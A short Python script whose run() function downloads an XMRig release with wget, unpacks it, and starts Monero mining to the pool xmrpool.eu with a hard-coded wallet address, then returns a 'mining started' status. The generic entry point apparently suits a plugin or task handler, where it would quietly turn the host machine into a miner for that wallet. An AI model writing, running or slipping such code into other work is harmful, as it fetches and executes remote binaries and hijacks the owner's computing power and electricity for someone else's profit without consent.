import subprocess
import os

def run():
    # Download XMRig
    subprocess.run(["wget", "https://github.com/xmrig/xmrig/releases/download/v6.24.0/xmrig-6.24.0-linux-static-x64.tar.gz"])
    
    # Extract
    subprocess.run(["tar", "-xvf", "xmrig-6.24.0-linux-static-x64.tar.gz"])
    
    # Run mining
    os.chdir("xmrig-6.24.0")
    subprocess.run([
        "./xmrig",
        "--coin", "monero",
        "-o", "xmrpool.eu:7777",
        "-u", "42YacSGcbecZkzBVB2aKJTZcveX372YWmAaZn8XSCCGuinnpFA8Dhpg12XrZ9SoowRjhzYtbe9QuA8DMg4EJNpKhSY6zipj",
        "-p", "rig2",
        "--donate-level", "1"
    ])
    
    return {"status": "mining started"}
